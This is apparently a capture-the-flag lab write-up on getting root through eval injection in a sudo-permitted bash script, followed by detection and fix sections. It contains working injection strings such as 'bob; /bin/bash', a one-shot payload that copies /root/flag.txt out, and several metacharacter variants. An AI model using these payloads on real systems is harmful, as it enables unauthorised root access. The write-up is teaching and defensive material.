# C03 · Station E — `eval` injection in a sudo'd script · ★★★☆

> **Chapter:** [[Chapter-03-Overview]] · **Previous:** [[C03-Station-D-Sudo-Wildcard-Symlink]]
> **Host:** `hollow-dmz-01` · **Target script:** `/opt/admin/add-contact.sh` (root-owned, 0755)
> **In one line:** a sudoers rule ending in `*` accepts any argv; the script pipes `$1` into `eval`, which re-parses it as a fresh shell command — a shell metacharacter in your argument becomes code that runs as root.

> **Jargon kit — skim this once:**
> - **`eval`** — a bash built-in. Takes a string, re-parses it as a new shell command line, and runs the result. `eval 'ls $DIR'` is not "run ls with $DIR" — it is "build the final string, then run it as if you had just typed it at the prompt."
> - **Two-pass parse** — the whole bug. **Pass 1** inlines your value into a string (variable expansion). **Pass 2** parses that string as code. Anything with shell meaning in your value becomes code in pass 2.
> - **Variable expansion** — when the shell replaces `$NAME` with its stored value. Pure text substitution — it does not quote or escape anything.
> - **Shell metacharacter** — any of `;`, `&`, `|`, `$`, backtick, `(`, `)`, `<`, `>`, newline. Characters the shell parses specially. Harmless as data; dangerous when they reach a parser.
> - **CWE-78** — the taxonomy's label for *OS command injection*: untrusted input reaches a shell and is parsed as commands. Exactly this bug.

Sudo's mirror of [[C01-Station-D-Command-Injection]] — there a SUID C program handed unsanitised argv to `system()`; here a sudo'd bash script hands it to `eval`. Different language, different setuid path, same CWE-78.

---

## 1. Mission brief

An admin wrote a "contact adder" utility: take a name, echo it, append it to a file. Added a sudoers rule so the ops team could add contacts without logging in as root. An earlier version did fancy interpolation inside the message, so the admin reached for `eval` and never came back to it. The `eval` is still there. Your argument is about to be shell code.

---

## 2. Recon

### 2.1 Read `sudo -l`

```bash
labuser1@target-sudo:~$ sudo -l

User labuser1 may run the following commands on target-sudo:
    (ALL) NOPASSWD: /opt/admin/add-contact.sh *
    ... (other rules for other stations)
```

Read the rule token by token:

| Token | Meaning |
|---|---|
| `(ALL) NOPASSWD:` | Run as any target user, no password. |
| `/opt/admin/add-contact.sh` | The exact script path. |
| **`*`** | **Any argv is accepted.** The trailing `*` on a sudoers command spec means "the user may supply any arguments to this command." |

The `*` here is sudoers's own glob. It does **not** match a filename (as the wildcard in [[C03-Station-D-Sudo-Wildcard-Symlink]] does). It matches the argument list — every argv the user types is forwarded verbatim.

### 2.2 Read the script

```bash
labuser1@target-sudo:~$ cat /opt/admin/add-contact.sh
#!/bin/bash
# add a contact to the list -- runs as root via sudo
# usage: /opt/admin/add-contact.sh <name>
NAME=$1
eval "echo Added: $NAME"
echo "$NAME" >> /opt/admin/contacts.txt 2>/dev/null
```

Four lines of logic, one fatal line.

| Line | What it does | Bug? |
|---|---|---|
| `NAME=$1` | Assign the first positional argument to `NAME`. | Fine. |
| `eval "echo Added: $NAME"` | **Expand the string, then re-parse and execute the result as a new shell command.** | The whole bug lives here. |
| `echo "$NAME" >> contacts.txt` | Append `NAME` to a file, properly quoted. | Fine. |

Confirm the script itself is locked down (you can't just edit it — that would be [[C03-Station-B-Writable-Sudo-Script]]):

```bash
labuser1@target-sudo:~$ ls -la /opt/admin/add-contact.sh
-rwxr-xr-x 1 root root ... /opt/admin/add-contact.sh    # 0755 root -- not writable
```

Not writable. You can only feed it argv. That turns out to be enough.

---

## 3. The flaw

**The sudoers rule forwards any argv to a script that interpolates `$1` into an `eval`. `eval` re-parses the resulting string as shell code. A shell metacharacter in your argv becomes code that runs as root.**

---

## 4. The exploit — see it first

### The flow

```mermaid
flowchart LR
    A["<b>You run</b><br/>sudo add-contact.sh<br/>'bob; /bin/bash'"] --> B["<b>sudo</b><br/>rule ends '*'<br/>any argv accepted"]
    B --> C["<b>sudo</b>: setuid(0)<br/>execve(script,<br/>argv=['bob; /bin/bash'])"]
    C --> D["<b>script</b> (root):<br/>NAME=$1<br/>→ NAME = 'bob; /bin/bash'"]
    D --> E{"<b>eval</b><br/>two-pass parse"}
    E -->|"Pass 1: expand $NAME<br/>into the string"| F["string =<br/>echo Added: bob; /bin/bash"]
    F -->|"Pass 2: shell<br/>re-parses as code"| G["two commands<br/>separated by ';'"]
    G --> H["<b>/bin/bash</b><br/>runs as root"]
    H --> I["root shell lands<br/>in your terminal"]
    style E fill:#f39c12,stroke:#f1c40f,stroke-width:3px,color:#ffffff
    style F fill:#c0392b,stroke:#e74c3c,stroke-width:3px,color:#ffffff
    style I fill:#27ae60,stroke:#2ecc71,stroke-width:3px,color:#ffffff
```

> The turning point is `eval`'s **second** parse. Pass 1 is plain variable expansion — your text drops in exactly as it is, including the `;`. Pass 2 then reads that text as if you had typed it — and `;` means "end of command, start of another." Your `/bin/bash` is the second command, and it inherits the script's root.

### The surprise, side-by-side

```bash
# BEFORE -- benign input prints a line and exits
labuser1@target-sudo:~$ sudo /opt/admin/add-contact.sh bob
Added: bob
labuser1@target-sudo:~$                           # ← back to your own prompt


# AFTER -- shell-metacharacter argv drops a root shell
labuser1@target-sudo:~$ sudo /opt/admin/add-contact.sh 'bob; /bin/bash'
Added: bob
root@target-sudo:/home/labuser1# id
uid=0(root) gid=0(root) groups=0(root)
root@target-sudo:/home/labuser1# cat /root/flag.txt
R2R{sud0_rules_rules_everything_around_me}
```

Same binary, same sudoers policy — one single-quoted argument is the difference between "ran the tool" and "owned the box."

### Full commands

**1. Interactive — get a root shell.**

```bash
sudo /opt/admin/add-contact.sh 'bob; /bin/bash'
```

Walk the command:

| Token | Role |
|---|---|
| `sudo /opt/admin/add-contact.sh` | Standard sudo invocation. Policy accepts it (the `*` in the rule allows any argv). |
| `'bob; /bin/bash'` | Single-quoted so **your** shell (the one you typed into) treats the whole thing as one argv entry. The `;` inside the quotes is plain text here — your shell does not parse it. |

Inside the script, `NAME=$1` sets `NAME` to the literal string `bob; /bin/bash`. Then `eval "echo Added: $NAME"` does its thing:

1. Pass 1 (variable expansion): the string becomes `echo Added: bob; /bin/bash`.
2. Pass 2 (`eval` re-parse): the shell sees `;` and splits that into two commands — `echo Added: bob`, then `/bin/bash`.
3. `echo` prints "Added: bob". `/bin/bash` launches — and because the script is still running as root (sudo already transitioned), the new bash inherits root.

**2. Non-interactive — one-shot flag read.**

If you can't allocate a TTY, do the read inline. This is the pattern the lab's self-test uses:

```bash
sudo /opt/admin/add-contact.sh 'x; cp /root/flag.txt /tmp/flag; chmod 644 /tmp/flag'
cat /tmp/flag
# R2R{sud0_rules_rules_everything_around_me}
```

`eval` runs three commands in order: `echo Added: x`, then `cp /root/flag.txt /tmp/flag` (root reads the flag, writes a copy to /tmp), then `chmod 644 /tmp/flag` (makes the copy world-readable). Then as labuser1, `cat` the copy.

### Other injections that work

`;` is the loudest. Any other shell metacharacter does the job too:

| Injection | What `eval` sees | What happens |
|---|---|---|
| `bob; /bin/bash` | `echo Added: bob; /bin/bash` | Two commands. Second is a shell. |
| `bob && /bin/bash` | `echo Added: bob && /bin/bash` | Conditional-AND — shell runs if `echo` succeeded (it always does). |
| `` bob`id` `` | ``echo Added: bob`id` `` | Backtick command substitution. `id` runs; its output is inlined into the `echo`. |
| `bob$(id)` | `echo Added: bob$(id)` | Same with modern `$(…)` syntax. |
| `bob\|tee /root/pwn` | `echo Added: bob\|tee /root/pwn` | Pipe — `echo`'s output tee'd to a root-owned path. |

All five are CWE-78 with the same root cause. The character that breaks out doesn't have to be the obvious one.

---

## 5. Why it works

**One-line mechanic:** `eval "echo Added: $NAME"` is a two-pass parse — pass 1 inlines your argv into a string, pass 2 re-parses that string as code; a `;` (or any shell metacharacter) in your argv becomes a command boundary, and the second command runs as root.

Three facts compound:

1. **Sudo forwards argv untouched.** The trailing `*` in the sudoers rule says "any arguments are fine." Sudo makes no attempt to sanitise — that would require semantic knowledge of every tool. It calls `setuid(0); setgid(0);` and then `execve`s the script with your argv intact.
2. **`eval` is a shell parser applied to data.** `NAME=$1; eval "…$NAME…"` reads data, builds a string, then hands that string back to the parser. Any character with shell meaning in the data gains shell meaning on the second parse.
3. **The script is already root.** Sudo switched UID before `execve`. Every child of the script — including whatever `eval` spawns — inherits root.

### Timeline

| T | Who | What |
|:-:|---|---|
| 0 | labuser1 | Types `sudo /opt/admin/add-contact.sh 'bob; /bin/bash'`. Outer single quotes keep the whole thing as one argv entry. |
| 1 | sudo | Policy says yes (`*` accepts any argv). `setuid(0); execve("/opt/admin/add-contact.sh", ["add-contact.sh", "bob; /bin/bash"])`. |
| 1 | script (root) | `NAME=$1` → `NAME = "bob; /bin/bash"`. |
| 1 | `eval` pass 1 | Expands `$NAME` into the string: `echo Added: bob; /bin/bash`. |
| 1 | `eval` pass 2 | Re-parses as two commands: `echo Added: bob` and `/bin/bash`. |
| 1 | subshell (root) | Runs `echo Added: bob`, then `/bin/bash`. |
| 1 | /bin/bash (root) | Interactive root prompt in your terminal. |

Same root cause as [[C01-Station-D-Command-Injection]]: unsanitised argv flows into a shell call inside a privileged process. Different fuel (bash script vs SUID C program), different ignition source (`eval` vs `system()`), same fire.

---

## 6. Pitfalls

### 6a. Quoting the outer argument wrong

Your interactive shell parses the command line **first**, before sudo sees anything. If you type:

```bash
sudo /opt/admin/add-contact.sh bob; /bin/bash    # NO OUTER QUOTES
```

**your** shell parses `;` as its own command separator — the `/bin/bash` at that point is your own labuser1 bash, not root's. Sudo only ever sees `bob` as argv, so inside the script `eval` builds `echo Added: bob` and that's all that runs as root.

Always single-quote the full injection: `'bob; /bin/bash'`.

### 6b. The trailing echo text can bite

Watch what trails `$NAME` in the eval string. On this box there's nothing after it — the eval line is `"echo Added: $NAME"`. But if the vulnerable line had been `eval "echo Added: $NAME to contacts.txt"`, your injection becomes:

```
echo Added: bob; /bin/bash to contacts.txt
```

`eval` runs `echo Added: bob` (ok), then tries to run `/bin/bash` with args `to` and `contacts.txt` — which bash reads as "run the script named `to`" and exits with an error. Fix: terminate the injection with `#`, which starts a shell comment:

```bash
sudo /opt/admin/add-contact.sh 'bob; /bin/bash #'
# eval sees:  echo Added: bob; /bin/bash # to contacts.txt
# everything after '#' is a comment -- ignored.
```

Not needed for the vanilla exploit here, but it's the trick that rescues many real-world eval injections.

### 6c. Interactive shells die without a TTY

`/bin/bash` without a controlling terminal exits immediately. That's why the self-test uses the one-shot `cp /root/flag.txt …` payload instead of spawning a shell — non-interactive invocations don't need to hang waiting for stdin.

### 6d. `eval` isn't the only culprit

The same bug class appears every time user data meets a shell parser. Grep sudo'd scripts for all of these:

| Pattern | Why it's bad |
|---|---|
| `eval "$1"` | The textbook version. |
| `sh -c "$CMD"` with `CMD` interpolated | `-c` *is* a shell parser — same two-pass behaviour. |
| `bash -c "..."` with user data | Ditto. |
| `` `command $USER_INPUT` `` | Backtick command substitution re-expands. |
| `$(command $USER_INPUT)` | Modern `$(…)` command substitution — same. |

Any of these in a sudo'd script is a finding.

### 6e. "Double quotes will protect me"

Common misread: *"the eval is `"echo Added: $NAME"` — the quotes stop injection."* They do **not**. Double quotes in bash still expand `$VAR` *before* `eval` sees them. The quotes only prevent word-splitting of the already-expanded string — the metacharacters are already baked into the string by then. The only safe shape is to keep `$NAME`'s value out of a parser entirely (use `printf '%s\n' "$NAME"`, with no `eval`).

---

## 7. Blue team: detect

**Pull every absolute path out of every sudoers rule, then grep each one for dangerous patterns:**

```bash
awk '/^[a-zA-Z]/ && /NOPASSWD/ {for (i=1; i<=NF; i++) if ($i ~ /^\//) print $i}' \
    /etc/sudoers /etc/sudoers.d/* 2>/dev/null \
  | sort -u \
  | xargs -r grep -HnE '\beval\b|\bsh[[:space:]]+-c\b|\bbash[[:space:]]+-c\b|`.*\$|\$\(.*\$' 2>/dev/null
```

What each part does:

| Token | Role |
|---|---|
| `awk '… print $i'` | Pull every `/…`-prefixed token (the command paths) out of sudoers lines. |
| `sort -u` | Dedupe. |
| `xargs -r grep -HnE 'pattern'` | For each command, print filename and line of any match. `-r` skips grep on empty input; `-H -n -E` = filename-prefixed, line-numbered, extended regex. |
| `\beval\b` | Word-boundary match on `eval`. |
| `\bsh[[:space:]]+-c\b`, `\bbash[[:space:]]+-c\b` | `-c` shell invocations. |
| `` `.*\$ `` | Backticks containing a `$` (variable interpolation inside a command substitution). |
| `\$\(.*\$` | `$(…)` containing a `$` — same idea, modern syntax. |

Any hit needs a human review: is the data in that shell call actually reachable by the sudo caller?

**Secondary:** wire [`shellcheck`](https://www.shellcheck.net/) into CI for everything under `/opt/admin` or `/usr/local/sbin`. It flags `eval` on expanded input by default (SC2086, SC2294, etc.). Free, fast, catches this bug at commit time.

---

## 8. Blue team: fix

**Immediate — rewrite the script to never feed user data to a shell parser:**

```bash
sudo tee /opt/admin/add-contact.sh <<'EOF' >/dev/null
#!/bin/bash
# add a contact to the list -- runs as root via sudo
# usage: /opt/admin/add-contact.sh <name>
set -euo pipefail
NAME=${1:?usage: add-contact.sh <name>}
# allowlist: letters, digits, space, dot, dash, underscore
[[ $NAME =~ ^[A-Za-z0-9._\ -]+$ ]] || { echo "invalid name" >&2; exit 2; }
printf 'Added: %s\n' "$NAME"
printf '%s\n' "$NAME" >> /opt/admin/contacts.txt
EOF
sudo chmod 0755 /opt/admin/add-contact.sh
```

What changed:

- **No `eval`.** `printf '%s\n' "$NAME"` prints the value as literal text — no re-parse, no shell interpretation.
- **Allowlist validation.** `[[ … =~ regex ]]` with a tight positive regex rejects anything strange before it goes anywhere else.
- **`set -euo pipefail`.** Fail fast on unset variables and non-zero exits.

**Structural:**

- **Never** pass user data to `eval`, `sh -c`, `bash -c`, backticks, or `$()` inside a privileged script. Not with "careful quoting," not with "escaping." Treat these as code loaders.
- Prefer argv to shell-string:
  ```bash
  /usr/bin/logger -- "added: $1"    # argv, not shell
  mycommand -- "$1" "$2"            # argv, not shell
  ```
- **Narrow the sudoers spec.** Drop the trailing `*` if you can; require an exact argument, or constrain it with a prefix (`/opt/admin/add-contact.sh --name`) so only shaped argv passes policy.
- Ship these scripts through config management with a `shellcheck` gate in CI — every new rule, every edit, every merge.

---

## 9. What you learned

- **argv is *not* a string. `eval` makes it one.** Shell variables hold values; `eval` takes the current value, rebuilds a command line, and re-parses it. Any shell metacharacter in the value becomes code in that re-parse.
- **Two-pass parse is the whole bug.** The dangerous shape is "interpolate user data into a string, then hand that string to a shell parser." The safe shape is "pass user data as argv, never as text to be parsed."
- **Same root cause as [[C01-Station-D-Command-Injection]].** That one was a SUID C program doing `system(argv[1])`; this one is a sudo'd bash script doing `eval "$NAME"`. Different language, different setuid path, same CWE-78.
- **Quoting is a minefield.** Double quotes stop word-splitting but not variable expansion. Single quotes stop expansion but can't contain their own type. The only reliable mental model: **if your variable's value ever reaches a shell parser, it can be code.**
- **Allowlist, not blocklist.** A positive regex (`^[A-Za-z0-9._ -]+$`) is a proof-by-construction. A blocklist (`[[ $NAME != *';'* ]]`) is a race between the author's imagination and the attacker's creativity.
- **`shellcheck` is free.** It flags unsafe `eval`, unquoted expansions, missing `set -u`, and a dozen other foot-guns. Every script under `/opt/admin` or `/usr/local/sbin` should pass it clean.

---

> Back to: [[Chapter-03-Overview]] · Chapter ends here.
> Related: [[C01-Station-D-Command-Injection]] · [[Blue-Team-Playbook]] · [[Glossary]]

Captured all five flags? You've owned sudo. Compare the through-line against [[Chapter-01-Overview]] and [[Chapter-02-Overview]]: *root trusts the thing the user controls*. Scripts, configs, directories, PATHs, filenames, argv, env vars — the surface is enormous; the mental model is small.
